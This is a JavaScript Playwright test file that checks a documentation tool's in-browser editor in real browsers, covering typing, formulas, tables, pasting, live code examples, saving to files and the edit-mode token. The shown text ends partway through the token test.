/*
	The editor in real browsers: node test/editor.mjs [chromium] [firefox] [webkit]
*/

import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { createHash } from "node:crypto";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import playwright from "playwright";
import { findProject, makeSite } from "../src/node.js";

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const TYPES = { html: "text/html", js: "text/javascript", css: "text/css", svg: "image/svg+xml", json: "application/json", webmanifest: "application/manifest+json", woff2: "font/woff2" };
let failed = 0;

const TEXT = "# The garden\n\nA *small* text with $x^2$.\n\n- [ ] one\n- [x] two\n\n| Plant | Days |\n| ----- | ---- |\n| Bean  | 55   |\n\nThe end.\n";
const PAGE = `<!doctype html><style>p { margin: 99px; color: red } body { font-family: serif }</style><div id="app"></div>
<script type="importmap">{"imports":{"lilact":"/node_modules/lilact/dist/lilact.min.js"}}</script>
<script type="module">
import Lilact from "lilact"; import { DocEditor } from "/dist/editor.js";
const h = Lilact.createElement;
function App() {
	const [value, setValue] = Lilact.useState(${JSON.stringify(TEXT)}), ref = Lilact.useRef();
	Object.assign(window, { value, setValue, editor: ref });
	return h(DocEditor, { value, editorRef: ref, onChange: setValue, onSave: x => { window.saved = x; }, onAddFile: async x => "pictures/" + x.name, colors: "light" });
}
Lilact.createRoot(document.getElementById("app")).render(h(App));
</script>`;

const site = makeSite({ ...findProject(path.join(root, "test/project")), options: { ...findProject(path.join(root, "test/project")).options, editor: true } }).files;
const server = http.createServer((request, response) => {
	const name = decodeURIComponent(new URL(request.url, "http://localhost").pathname).slice(1), type = { "Content-Type": TYPES[name.split(".").at(-1)] ?? "text/plain" };
	if (name === "component.html") return void response.writeHead(200, type).end(PAGE);
	const file = path.join(root, name);
	if (/^(?:dist|theme|node_modules)\//.test(name) && fs.existsSync(file)) return void response.writeHead(200, type).end(fs.readFileSync(file));
	const x = site.get(name.startsWith("site/") ? name.slice(5) : "");
	if (x === undefined) return void response.writeHead(404).end();
	response.writeHead(200, type).end(x.copy ? fs.readFileSync(x.copy) : x);
});
await new Promise(resolve => server.listen(0, resolve));
const address = `http://localhost:${server.address().port}/`;

// npx lilact-doc --edit, with a copy of the test project
async function startServer(folder, port = 0, ...more) {
	const child = spawn(process.execPath, [path.join(root, "bin/lilact-doc.js"), folder, "--edit", "--port", String(port || 4650 + Math.floor(Math.random() * 300)), ...more], { stdio: "pipe" });
	let output = "";
	child.stderr.on("data", x => { output += x; });
	const url = await new Promise((resolve, reject) => {
		child.stdout.on("data", x => { output += x; const found = output.match(/http:\S+/)?.[0]; if (found) resolve(found); });
		child.on("exit", () => reject(new Error(output)));
	});
	const token = () => output.match(/\b[0-9a-f]{32}\b(?![^]*\b[0-9a-f]{32}\b)/)[0]; // the last one
	return { url: url.split("#")[0], begin: url, token, port: Number(new URL(url).port), stop: () => new Promise(resolve => { if (child.signalCode || child.exitCode !== null) return resolve(); child.removeAllListeners("exit"); child.on("exit", resolve); child.kill(); }) };
}
async function withProject(run, port, { more = [], prepare } = {}) {
	const folder = fs.mkdtempSync(path.join(os.tmpdir(), "lilact-doc-"));
	fs.cpSync(path.join(root, "test/project"), folder, { recursive: true });
	prepare?.(folder);
	const started = await startServer(folder, port, ...more);
	const read = name => fs.existsSync(path.join(folder, name)) ? fs.readFileSync(path.join(folder, name), "utf8") : undefined;
	const write = (name, text) => fs.writeFileSync(path.join(folder, name), text);
	try { return await run({ ...started, folder, read, write, server: started }); }
	finally { await started.stop(); fs.rmSync(folder, { recursive: true, force: true }); }
}
async function until(check, message, time = 9000) {
	for (const end = Date.now() + time; ; ) {
		let result, problem;
		try { result = await check(); } catch (error) { problem = error; }
		if (result) return result;
		if (Date.now() > end) throw problem ?? new Error(message);
		await new Promise(resolve => setTimeout(resolve, 60));
	}
}

const component = async page => {
	await page.goto(`${address}component.html`);
	await page.locator("h1").waitFor();
	return { type: x => page.keyboard.type(x), press: async (...list) => { for (const x of list) await page.keyboard.press(x); }, text: () => page.evaluate(() => value), is: async (text, note) => { await until(async () => (await page.evaluate(() => value)) === text).catch(async () => assert.equal(await page.evaluate(() => value), text, note)); } };
};

const TESTS = {
	async "writing"(page) {
		const { type, press, is } = await component(page);
		await page.getByText("The end.").click();
		await press("End", "Enter");
		await type("One **two");
		await press("Enter");
		await type("- a");
		await press("Enter", "Tab");
		await type("b");
		await press("Enter", "Enter", "Enter");
		await type("```js");
		await press("Enter");
		await type("f(() => {");
		await press("Enter");
		await type("g();");
		const own = "One **two\n\n- a\n  - b\n\n```js\nf(() => {\n  g();\n```\n";
		await is(`${TEXT}\n${own}`);
		await press("ArrowDown", "ArrowDown", "End", "Enter");
		await type("Last.");
		await press("Backspace", "Backspace", "Control+Backspace");
		await is(`${TEXT}\n${own}`, "words are removed");
		await press("Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z", "Control+z");
		await is(TEXT, "all is undone");
	},
	async "the caret stays where the last key has put it"(page) {
		const { type, text } = await component(page);
		await page.locator("em").click();
		const wrong = [];
		for (let i = 0; i < 10; i++) {
			await page.keyboard.press("ArrowUp");
			await page.evaluate(() => { // the page is drawn again between the key and the news about it, as by a mouse that is over another block now
				const find = root => root.querySelector(".is-open .source-text") ?? [...root.querySelectorAll("*")].map(x => x.shadowRoot && find(x.shadowRoot)).find(Boolean);
				document.addEventListener("keydown", event => { if (event.key === "End") setTimeout(() => { for (const x of find(document).getRootNode().querySelectorAll("[data-block]")) x.dispatchEvent(new PointerEvent("pointerover", { bubbles: true, composed: true, pointerType: "mouse" })); }); }, { once: true });
				document.addEventListener("selectionchange", event => event.stopImmediatePropagation(), { once: true, capture: true });
			});
			await page.keyboard.press("End");
			await page.waitForTimeout(20);
			await type("!"); // it is written where the caret is
			if (!(await text()).startsWith("# The garden!\n")) wrong.push((await text()).split("\n")[0]);
			await page.keyboard.press("Backspace");
			await page.keyboard.press("ArrowDown");
			await page.keyboard.press(i % 2 ? "Home" : "ArrowLeft");
		}
		assert.deepEqual(wrong, []);
	},
	async "the click finds its place, and the arrows go on"(page) {
		const { type, press, is } = await component(page);
		const box = await page.locator("em").boundingBox();
		await page.mouse.click(box.x + box.width - 1, box.y + box.height / 2);
		await type("X");
		await is(TEXT.replace("*small*", "*smallX*"));
		await press("ArrowUp");
		await press("End");
		await type("!");
		await press("ArrowDown", "ArrowDown", "Home");
		await type("Y");
		await is(TEXT.replace("*small*", "*smallX*").replace("garden", "garden!").replace("- [ ]", "Y- [ ]"));
	},
	async "marks, links and the menu"(page) {
		const { type, press, is } = await component(page);
		await page.getByText("The end.").dblclick({ position: { x: 45, y: 10 } });
		await page.locator(".bubble").waitFor();
		await page.locator(".bubble").getByLabel("Bold").click();
		await is(TEXT.replace("The end.", "The **end**."));
		await press("Control+b", "Control+i");
		await is(TEXT.replace("The end.", "The *end*."));
		await press("Control+i", "Control+k");
		await type("https://a.b");
		await is(TEXT.replace("The end.", "The [end](https://a.b)."));
		await press("End", "Enter");
		await type("/for");
		await page.getByRole("option", { name: "Formula" }).waitFor();
		await press("Enter");
		await type("\\fr");
		await page.getByRole("option", { name: "frac fraction" }).waitFor();
		await press("Enter");
		await type("1");
		await is(`${TEXT.replace("The end.", "The [end](https://a.b).")}\n$$\n\\frac{1}{}\n$$\n`);
		await page.locator(".formula-result .katex").waitFor();
	},
	async "help with formulas"(page) {
		const { type, press } = await component(page);
		const formula = async x => { const text = () => page.locator(".math-source").innerText(); await until(async () => (await text()).trim().replace(/\n+/g, "\n") === `$$\n${x}\n$$`, `it is ${x}`).catch(async () => assert.equal(await text(), x)); };
		await page.getByText("The end.").click();
		await press("End", "Enter");
		await type("/for");
		await press("Enter");
		await type("\\frac{1");
		await press("Tab");
		await type("{2");
		await press("Tab");
		await type(" + \\alfa");
		await page.getByRole("button", { name: "Correct it: \\alpha" }).click();
		await formula("\\frac{1}{2} + \\alpha");
		await page.getByRole("searchbox").fill("less or equal");
		await press("Enter");
		await type("\\begin{cases}a");
		await press("Enter");
		await type("b");
		await formula("\\frac{1}{2} + \\alpha\\leq \\begin{cases}\na \\\\\nb\n\\end{cases}");
		await page.getByRole("button", { name: "Add a column" }).click();
		await type("c");
		await formula("\\frac{1}{2} + \\alpha\\leq \\begin{cases}\na &  \\\\\nb & c\n\\end{cases}");
	},
	async "a formula is filled in by its fields"(page) {
		const { type, press } = await component(page);
		const formula = async x => { const now = async () => (await page.locator(".math-source").innerText()).trim().replace(/\n+/g, "\n"); await until(async () => await now() === `$$\n${x}\n$$`, `it is ${x}`, 3000).catch(async () => assert.equal(await now(), x)); };
		const put = async name => { await page.getByRole("searchbox").fill(name); await press("Enter"); };
		await page.getByText("The end.").click();
		await press("End", "Enter");
		await type("/for");
		await press("Enter");
		await put("matrix round");
		await type("a"); await press("Tab"); await type("b"); await press("Enter"); await type("d"); await press("Enter"); await type("f");
		await formula("\\begin{pmatrix} a & b \\\\  & d \\\\ f &  \\end{pmatrix}");
		await page.getByRole("button", { name: "Remove this row" }).click();
		await page.getByRole("button", { name: "Add a column" }).click();
		await type("x");
		await page.locator(".formula-parts select").selectOption("bmatrix");
		await formula("\\begin{bmatrix} a &  & b \\\\  & x & d \\end{bmatrix}");
		await press("Escape");
		await put("fraction");
		await type("1+"); await put("root square"); await type("y^{2"); await press("Tab"); await type("3"); await press("Tab"); await type("z");
		await formula("\\begin{bmatrix} a &  & b \\\\  & x & d \\end{bmatrix}\\frac{1+\\sqrt{y^{2}}}{3}z");
		await page.locator(".formula-result [data-part]", { hasText: /^3$/ }).last().click();
		assert.equal(await page.evaluate(() => { const find = x => x.activeElement?.shadowRoot ? find(x.activeElement.shadowRoot) : x.activeElement; return find(document).getAttribute("aria-label"); }), "Bottom");
		await type("4"); await press("Control+z"); await type("5");
		await formula("\\begin{bmatrix} a &  & b \\\\  & x & d \\end{bmatrix}\\frac{1+\\sqrt{y^{2}}}{35}z");
	},
	async "tables and tasks"(page) {
		const { type, press, is } = await component(page);
		await page.locator("td").first().click();
		await type(" and more");
		await press("Tab", "Tab");
		await type("Pea");
		await press("Tab");
		await type("60");
		const table = "| Plant         | Days |\n| ------------- | ---- |\n| Bean and more | 55   |\n| Pea           | 60   |";
		const text = TEXT.replace(/\| Plant[^]*55   \|/, table);
		await is(text);
		await page.getByRole("button", { name: "Remove the column" }).click();
		await is(text.replace(table, "| Plant         |\n| ------------- |\n| Bean and more |\n| Pea           |"));
		await press("Control+z");
		await is(text);
		const box = await page.locator("li.task").first().boundingBox();
		await page.mouse.click(box.x + 6, box.y + 12);
		await is(text.replace("[ ]", "[x]"));
	},
	async "several blocks, and moving them"(page) {
		const { press, is } = await component(page);
		await page.getByText("The end.").click();
		await press("Alt+ArrowUp");
		await is("# The garden\n\nA *small* text with $x^2$.\n\n- [ ] one\n- [x] two\n\nThe end.\n\n| Plant | Days |\n| ----- | ---- |\n| Bean  | 55   |\n");
		await press("Escape", "Shift+ArrowUp", "Delete");
		await is("# The garden\n\nA *small* text with $x^2$.\n\n| Plant | Days |\n| ----- | ---- |\n| Bean  | 55   |\n");
		await press("Control+a", "Backspace");
		await is("");
		await press("Control+z", "Control+z", "Control+z");
		await is(TEXT);
		const [grip, first] = [page.locator(".grip"), await page.locator("h1").boundingBox()];
		await page.getByText("The end.").hover();
		const box = await grip.boundingBox();
		await page.mouse.move(box.x + 10, box.y + 10);
		await page.mouse.down();
		await page.mouse.move(first.x + 10, first.y + 60, { steps: 4 });
		await page.mouse.move(first.x + 10, first.y + 5, { steps: 4 });
		await page.mouse.up();
		await is(`The end.\n\n${TEXT.replace("\nThe end.\n", "")}`);
	},
	async "pasting"(page) {
		const { is, press } = await component(page);
		const paste = data => page.evaluate(data => {
			const transfer = new DataTransfer;
			for (const [type, x] of Object.entries(data)) type === "file" ? transfer.items.add(new File(["x"], x, { type: "image/png" })) : transfer.setData(type, x);
			const { shadowRoot } = document.querySelector("#app > div");
			const event = new ClipboardEvent("paste", { bubbles: true, cancelable: true, composed: true });
			Object.defineProperty(event, "clipboardData", { value: transfer }); // Firefox makes an empty one for an event of a script
			shadowRoot.activeElement.dispatchEvent(event);
		}, data);
		await page.getByText("The end.").click();
		await press("End", "Enter");
		await paste({ "text/plain": "x", "text/html": "<h2>Title</h2><p>A <b>bold</b> <a href=\"https://a.b/\">link</a></p><ul><li>one<ul><li>two</li></ul></li></ul>" });
		await is(`${TEXT}\n## Title\n\nA **bold** [link](https://a.b/)\n\n- one\n  - two\n`);
		await press("Control+z");
		await page.getByText("The end.").dblclick({ position: { x: 45, y: 10 } });
		await paste({ "text/plain": "https://c.d" });
		await is(TEXT.replace("The end.", "The [end](https://c.d)."));
		await paste({ file: "my-cat.png" });
		await is(TEXT.replace("The end.", "The [end](https://c.d)![my cat](pictures/my-cat.png)."));
	},
	async "composing words, like with the keyboards of phones"(page, name) {
		if (name !== "chromium") return "only in Chromium";
		const { is, press } = await component(page), client = await page.context().newCDPSession(page);
		await page.getByText("The end.").click();
		await press("End");
		for (const text of [" ", " に", " にほ", " にほん"]) await client.send("Input.imeSetComposition", { text, selectionStart: text.length, selectionEnd: text.length });
		await client.send("Input.insertText", { text: " 日本" });
		await is(TEXT.replace("The end.", "The end. 日本"));
		await press("Backspace");
		await is(TEXT.replace("The end.", "The end. 日"));
	},
	async "a text from outside, and the styles of the page"(page) {
		const { is, press, type } = await component(page);
		assert.notEqual(await page.locator("p").first().evaluate(x => getComputedStyle(x).color), "rgb(255, 0, 0)");
		await page.getByText("The end.").click();
		await press("End");
		await page.evaluate(() => setValue(value.replace("garden", "field")));
		await page.getByText("The field").waitFor();
		await type("!");
		await is(TEXT.replace("garden", "field").replace("The end.", "The end.!"), "the open block stays open");
		await press("Control+s");
		assert.equal(await page.evaluate(() => saved), TEXT.replace("garden", "field").replace("The end.", "The end.!"));
	},

	async "--edit: pages"(page) {
		await withProject(async ({ url, token, read, write }) => {
			await page.goto(`${url}start.html#token=${token()}`);
			await page.locator(".edit-box p").first().click();
			await page.keyboard.press("Home");
			await page.keyboard.type("Mine. ");
			write("docs/01-start.md", `${read("docs/01-start.md")}\nFrom outside.\n`);
			await until(() => /Mine\. Draw/.test(read("docs/01-start.md")) && /From outside\./.test(read("docs/01-start.md")), "both of the changes are in the file");
			await page.getByText("From outside.").waitFor();

			await page.locator(".edit-state", { hasText: "Saved" }).waitFor();
			await page.keyboard.type("Again. ");
			write("docs/01-start.md", read("docs/01-start.md").replace("Mine.", "Yours."));
			await page.locator(".edit-state", { hasText: "Changed at two places" }).click();
			assert.match(read("docs/01-start.md"), /Yours\. Draw/);
			await page.getByRole("button", { name: "Keep mine" }).click();
			await until(() => /Mine\. Again\. Draw/.test(read("docs/01-start.md")), "the decision is written");

			await page.getByRole("button", { name: "More", exact: true }).click();
			await page.getByRole("option", { name: "New page" }).click();
			await page.getByLabel("Title").fill("My first page");
			await page.getByRole("button", { name: "Make the page" }).click();
			await page.waitForURL(/my-first-page\.html$/);
			await page.locator(".after").click();
			await page.keyboard.type("Use [[Butt");
			await page.getByRole("option", { name: "ButtonProps" }).waitFor();
			await page.keyboard.press("Enter");
			await page.keyboard.press("Enter");
			await page.keyboard.type("## A section");
			await until(() => read("docs/my-first-page.md") === "# My first page\n\nUse [[Button]]\n\n## A section\n", "the page is written");
			await page.locator("#sidebar").getByText("My first page").waitFor();
		});
	},
	async "--edit: the source beside the page"(page) {
		await withProject(async ({ url, begin, token, read }) => {
			const panel = page.locator(".code-panel"), area = panel.locator("textarea"), source = page.locator("#Button > header .source");
			await page.goto(`${url}api/Button.html`); // without the token
			await page.locator(".edit-toggle", { hasText: "Done" }).click();
			await source.click();
			await panel.getByRole("heading", { name: "Button.tsx" }).waitFor();
			assert.ok(page.url().endsWith("/api/Button.html"));
			assert.equal(await area.inputValue(), read("src/Button.tsx"));
			const line = read("src/Button.tsx").split("\n").findIndex(x => x.includes("export function Button("));
			assert.deepEqual(await panel.evaluate(x => { const field = x.querySelector("textarea"), mark = x.querySelector("mark.is-here").getBoundingClientRect(), number = x.querySelectorAll(".lines span"); return [field.readOnly, [...number].findIndex(y => Math.abs(y.getBoundingClientRect().top - mark.top) < 2), field.value.slice(0, field.selectionStart).split("\n").length - 1]; }), [true, line, line]);
			assert.equal(await panel.getByRole("button", { name: /All files|Rename|Remove/ }).count(), 0);

			// it can be changed while the page is edited, and the page follows
			await panel.getByRole("button", { name: "Edit" }).click();
			await page.getByLabel("Token").fill(token());
			await page.keyboard.press("Enter");
			await until(() => area.evaluate(x => !x.readOnly && x === document.activeElement), "it can be written"); // the caret is at the line then
			await area.evaluate(x => { const at = x.value.indexOf("easy to press") + 13; x.focus(); x.setSelectionRange(at, at); });
			await page.keyboard.type(" and nice");
			await until(() => read("src/Button.tsx").includes("easy to press and nice"), "it is in the file");
			await page.locator("#Button").getByText("easy to press and nice").waitFor();
			await page.locator(".edit-toggle", { hasText: "Done" }).click();
			await until(() => area.evaluate(x => x.readOnly), "it is only for reading again");
			await panel.getByRole("button", { name: "Close" }).click();
			await panel.waitFor({ state: "detached" });
		});
	},
	async "--edit: the links"(page) {
		await withProject(async ({ begin, url, read, write }) => {
			await page.context().route("https://example.com/**", x => x.fulfill({ body: "Outside" }));
			write("docs/01-start.md", "# Start\n\nGo to [the formulas](02-math.md) or to [a place](https://example.com/there), and to the [part](#part).\n\n## Part\n\nThe end.\n");
			await page.goto(begin.replace("#", "start.html#"));
			const bar = page.getByRole("toolbar", { name: "Link" }), link = x => page.locator(".edit-box .finished a", { hasText: x });
			await link("the formulas").waitFor();
			await page.evaluate(() => { window.is_same = true; });

			// a click is for writing, and the bar tells where the link leads
			await link("the formulas").hover();
			await bar.getByText("math.html").waitFor();
			await page.mouse.move(5, 500);
			await bar.waitFor({ state: "detached" });
			await link("the formulas").click();
			await page.locator(".edit-box .source-text").waitFor();
			await bar.getByText("math.html").waitFor();
			await page.keyboard.press("End");
			await bar.waitFor({ state: "detached" });
			await page.keyboard.type(" Yes");

			// with Ctrl, also in the source, and what is written is saved
			const command = await page.evaluate(() => /Mac/.test(navigator.platform)) ? "Meta" : "Control";
			await page.locator(".source-text").getByText("the formulas").click({ modifiers: [command] });
			await page.getByRole("heading", { name: "Formulas" }).waitFor();
			assert.ok(await page.evaluate(() => window.is_same && location.pathname === "/math.html"));
			assert.match(read("docs/01-start.md"), /Yes/);
			await page.goBack();
			await link("a place").waitFor();
			const [tab] = await Promise.all([page.waitForEvent("popup"), link("a place").click({ modifiers: [command] })]);
			assert.equal(tab.url(), "https://example.com/there");
			await tab.close();
			await link("part").hover();
			await bar.getByText("#part").waitFor(); // the one of the link before stays for a moment, so the mouse can reach it over another link
			await bar.getByRole("button", { name: "Open the link" }).click();
			await page.waitForURL(`${url}start.html#part`);
			await link("the formulas").click();
			await bar.waitFor();
			await page.keyboard.press("Alt+Enter");
			await page.getByRole("heading", { name: "Formulas" }).waitFor();
		});
	},
	async "--edit: a code becomes a live example"(page) {
		await withProject(async ({ begin, read, write }) => {
			const own = text => () => read("docs/01-start.md").includes(text);
			write("docs/01-start.md", "# Start\n\nText.\n\n```tsx\nexport default () => <b>one</b>;\n```\n\n```bash\nnpm i\n```\n");
			await page.goto(begin.replace("#", "start.html#"));
			const live = page.locator(".live-switch");
			await page.locator(".edit-box .finished", { hasText: "export default" }).click();
			await live.click();
			assert.equal(await live.getAttribute("aria-pressed"), "true");
			await page.keyboard.press("Control+End");
			await page.locator(".edit-box p", { hasText: "Text." }).click();
			await live.waitFor({ state: "detached" });
			await until(own("```tsx live\nexport"), "it isn't in the file");

			// what is shown of it
			write("docs/01-start.md", read("docs/01-start.md").replace("<b>one</b>;", "{ console.log(\"%s flowers\", 2, { a: [1, \"b\"] }, new Map([[1, null]])); return <b>one</b>; };"));
			const example = page.locator(".edit-box .live"), option = name => page.getByRole("checkbox", { name });
			await example.locator("pre", { hasText: "flowers" }).click();
			await option("Show what it writes to the console").click();
			await until(own("```tsx live console\n"), "the console isn't in the file");
			await option("Show the code to the readers").click();
			assert.equal(await option("Show the code to the readers").getAttribute("aria-checked"), "false");
			await until(own("```tsx live console hide\n"), "the code isn't hidden in the file");
			await page.locator(".edit-box p", { hasText: "Text." }).click();
			await example.locator(".console").getByText("2 flowers { a: [1, \"b\"] } Map { 1 => null }").waitFor();
			assert.equal(await example.locator(".code").isVisible(), false);

			// a new one, by the menu
			await page.keyboard.press("End");
			await page.keyboard.press("Enter");
			await page.keyboard.type("/live");
			await page.keyboard.press("Enter");
			await page.keyboard.type("<i>two</i>");
			await until(own("```tsx live\n<i>two</i>\n```"), "it isn't in the file");
			await live.click();
			await until(own("```tsx\n<i>two</i>\n```"), "it isn't in the file");

			await page.locator(".edit-box .finished", { hasText: "npm i" }).click();
			await page.locator(".edit-box .source-text", { hasText: "npm i" }).waitFor();
			assert.equal(await live.count(), 0);
			await page.frameLocator(".edit-box [data-live] iframe").getByText("one").waitFor();
		});
	},
	async "--edit: the comments of the code"(page) {
		await withProject(async ({ url, token, read, write }) => {
			const before = read("src/Button.tsx");
			write("src/hooks.ts", read("src/hooks.ts").replace(/\/\*\* Joins.*\n/, ""));
			await page.goto(`${url}api/Button.html#token=${token()}`);
			await page.locator(".edit-toggle", { hasText: "Done" }).waitFor();
			await page.locator("#Button .editable-text p").first().click();
			await page.locator("#Button .source-text").first().waitFor();
			await page.keyboard.press("End");
			await page.keyboard.type(" It is nice.");
			await page.keyboard.press("Escape");
			await page.locator("#Button .editable-text", { hasText: "It is nice." }).first().waitFor();
			await until(() => read("src/Button.tsx") !== before, "the comment is written");
			assert.equal(read("src/Button.tsx"), before.replace("A button that is easy to press.", "A button that is easy to press. It is nice."));

			await page.goto(`${url}api/hooks.html`);
			await page.locator(".edit-toggle", { hasText: "Done" }).waitFor();
			const hooks = read("src/hooks.ts"), empty = page.locator(".entry .editable-text:empty").first();
			const name = await empty.evaluate(x => JSON.parse(x.dataset.place).name);
			await empty.click();
			await page.locator(".entry .source-text").first().waitFor();
			await page.keyboard.type("New words.");
			await page.keyboard.press("Escape");
			await page.locator(".entry", { hasText: "New words." }).waitFor();
			await until(() => /New words/.test(read("src/hooks.ts")), "the comment is written");
			assert.equal(read("src/hooks.ts").replace(/[ \t]*\/\*\* New words\. \*\/\n/, ""), hooks);
			assert.match(read("src/hooks.ts"), new RegExp(`/\\*\\* New words\\. \\*/\\n.*\\b${name}\\b`));
		});
	},
	async "--edit: what is taken back while it is being saved"(page) {
		await withProject(async ({ begin, url, read }) => {
			const asked = [];
			page.on("request", x => { if (x.url().endsWith("lilact-doc-api")) asked.push(JSON.parse(x.postData()).action); });
			await page.route("**/lilact-doc-api", async route => { const answer = await route.fetch(); await new Promise(r => setTimeout(r, 900)); await route.fulfill({ response: answer }).catch(() => {}); });
			for (const [address, file] of [["start.html", "docs/01-start.md"], ["api/Button.html", "src/Button.tsx"]]) {
				const text = read(file);
				await page.goto(`${url}${address}#${begin.split("#")[1]}`);
				if (address.startsWith("api")) { await page.locator(".edit-toggle[aria-pressed=true]").waitFor(); await page.waitForTimeout(1200); await page.locator("article [data-place] p, main [data-place] p").first().click(); }
				else await page.locator(".edit-box p").first().click();
				await page.locator(".source-text").waitFor();
				await page.keyboard.press("End");
				await page.keyboard.type("x");
				await until(() => read(file) !== text, "it is saved");
				await page.keyboard.press("Backspace");
				await until(() => read(file) === text, "it is as before");
				await page.locator(".edit-state", { hasText: /^Saved$/ }).waitFor();
			}
			assert.ok(!asked.includes("remove"));
		});
	},
	async "--edit: two comments of a file, one right after the other"(page) {
		await withProject(async ({ begin, url, read, write }) => {
			await page.route("**/lilact-doc-api", async route => { const answer = await route.fetch(); await new Promise(r => setTimeout(r, 500)); await route.fulfill({ response: answer }).catch(() => {}); });
			const before = read("src/hooks.ts");
			await page.goto(`${url}api/hooks.html#${begin.split("#")[1]}`);
			await page.locator(".edit-toggle[aria-pressed=true]").waitFor();
			await page.waitForTimeout(1200);
			await page.locator("article [data-place] p, main [data-place] p").filter({ hasText: "Keeps a number." }).first().click();
			await page.locator(".source-text").first().waitFor();
			await page.keyboard.press("End");
			await page.keyboard.type(" One.");
			const other = page.locator("article [data-place] p, main [data-place] p").filter({ hasText: "Joins two of the same kind." }).first();
			for (let i = 0; i < 3; i++) await other.click({ timeout: 1000 }).catch(() => {}); // the first is still being saved
			await until(() => read("src/hooks.ts") !== before, "the first is saved");
			await until(async () => await page.locator(".source-text", { hasText: "Joins two" }).count() || void await other.click({ timeout: 1000 }).catch(() => {}), "the second is open");
			await page.keyboard.press("End");
			await page.keyboard.type(" Two.");
			await until(() => /kind\. Two\./.test(read("src/hooks.ts")), "the second is saved");
			await page.locator(".edit-state", { hasText: /^Saved$/ }).waitFor();
			assert.equal(read("src/hooks.ts"), before.replace("Keeps a number.", "Keeps a number. One.").replace("same kind.", "same kind. Two."));
		});
	},
	async "--edit: lost answers, and a page that is opened without the server"(page, name) {
		await withProject(async ({ begin, url, read, port, folder, server }) => {
			let lost = 0;
			await page.route("**/lilact-doc-api", async route => {
				const is_write = JSON.parse(route.request().postData()).action === "write", answer = await route.fetch().catch(() => undefined);
				if (is_write) lost++;
				if (!answer || is_write && lost < 3) return route.abort();
				await route.fulfill({ response: answer });
			});
			await page.goto(`${url}start.html#${begin.split("#")[1]}`);
			await page.locator(".edit-box p").first().click();
			await page.keyboard.press("End");
			await page.keyboard.type(" One.");
			await until(() => lost >= 2 && /One\./.test(read("docs/01-start.md")), "it is sent again without writing more", 20000).catch(async error => { throw new Error(`${error.message}. Lost: ${lost}, ${await page.locator(".edit-state").innerText()}, ${JSON.stringify(read("docs/01-start.md").slice(0, 90))}`); });
			await page.locator(".edit-state", { hasText: /^Saved$/ }).waitFor();
			if (name !== "chromium") return; // the pages without the server need a service worker, that isn't in all of the test browsers

			await page.evaluate(() => navigator.serviceWorker.ready);
			await page.reload();
			await page.locator(".edit-box p").first().click();
			await server.stop();
			await page.keyboard.press("End");
			await page.keyboard.type(" Two.");
			await page.locator(".edit-state", { hasText: "until the server is back" }).waitFor();
			await page.waitForTimeout(1500);
			await page.reload();
			await page.locator(".edit-box p", { hasText: "Two." }).first().click();
			await page.keyboard.press("End");
			await page.keyboard.type(" Three.");
			await page.locator(".edit-state", { hasText: "until the server is back" }).waitFor();
			const again = await startServer(folder, port);
			try {
				await page.locator(".edit-state", { hasText: "the token is needed" }).click({ timeout: 20000 });
				await page.getByLabel("Token").fill(again.token());
				await page.keyboard.press("Enter");
				await until(() => /One\. Two\. Three\./.test(read("docs/01-start.md")), "all is there", 20000);
			}
			finally { await again.stop(); }
		});
	},
	async "--edit: a click on a text that is changed at this moment"(page) {
		await withProject(async ({ begin, read, write }) => {
			await page.goto(begin.replace("#", "start.html#"));
			const text = page.locator(".edit-box .finished p").first();
			await text.waitFor();
			const { x, y } = await text.boundingBox();
			await page.mouse.move(x + 20, y + 10);
			await page.mouse.down();
			write("docs/01-start.md", read("docs/01-start.md").replace("Draw a button", "Draw two buttons"));
			await page.getByText("Draw two buttons").waitFor();
			await page.mouse.up();
			await page.locator(".edit-box .source-text", { hasText: "Draw two buttons" }).waitFor();
		});
	},
	async "--edit: another page is opened while this one is drawn again"(page) {
		await withProject(async ({ begin, read, write }) => {
			await page.goto(begin.replace("#", "start.html#"));
			await page.locator(".edit-box .finished p").first().waitFor();
			await page.evaluate(() => { const { fetch } = window; window.asked = 0; window.fetch = async (x, ...more) => { if (/start\.html/.test(x.url ?? x)) { window.asked++; await new Promise(resolve => setTimeout(resolve, 700)); } return fetch(x, ...more); }; });
			const change = text => write("docs/01-start.md", `${read("docs/01-start.md")}\n${text}\n`);
			change("One more.");
			await until(() => page.evaluate(() => window.asked === 1), "it is drawn again");
			await page.locator(".sidebar").getByText("Formulas", { exact: true }).click();
			change("And another one."); // this one begins when the other page is about to be shown
			await page.waitForURL(/math\.html$/);
			await page.waitForTimeout(1800);
			assert.equal(await page.locator("main h1").innerText(), "Formulas");
		});
	},
	async "--edit: two projects at the same address"(page) {
		await withProject(async first => {
			await page.goto(`${first.url}start.html#token=${first.token()}`);
			await page.locator(".edit-box p").first().click();
			await first.stop();
			await page.keyboard.type("Lost ");
			await page.locator(".edit-state", { hasText: "until the server is back" }).waitFor();
			await withProject(async second => {
				const text = second.read("docs/01-start.md");
				await page.goto("about:blank");
				await page.goto(`${second.url}start.html#token=${second.token()}`);
				await page.locator(".edit-box p").first().click();
				await page.locator(".edit-state", { hasText: /^Saved$/ }).waitFor();
				assert.equal(second.read("docs/01-start.md"), text);
			}, first.port);
		});
	},
	async "--edit: the token"(page) {
		await withProject(async ({ url, token, read }) => {
			const text = read("docs/01-start.md"), old = token();
			await page.goto(`${url}start.html`);
			await page.getByLabel("Token").fill("0".repeat(32));
			await page.keyboard.press("Enter");
			await page.locator("dialog .problem", { hasText: "needs the token" }).waitFor();
			await page.getByRole("button", { name: "Cancel" }).click(); // writing is still possible
			await page.locator(".edit-box p").first().click();
			await page.keyboard.type("Hey ");
			await page.locator(".edit-state", { hasText: "the token is needed" }).click();
			assert.equal(read("docs/01-start.md"), text);
			await page.getByRole("button", { name: "Print a new one" }).click();
			await page.getByText("A new one is in the command line").waitFor();
			await until(() => token() !== old, "it is printed");
			assert.ok(!(await page.content()).includes(token()));
			await page.getByLabel("Token").fill(token());
			await page.keyboard.press("Enter");
			await until(() => read("docs/01-start.md").includes("Hey "), "it is saved");
			const second = await page.context().newPage(); // it is kept for the other pages
			await second.goto(`${url}start.html`);
			await second.locator("article p").first().click();
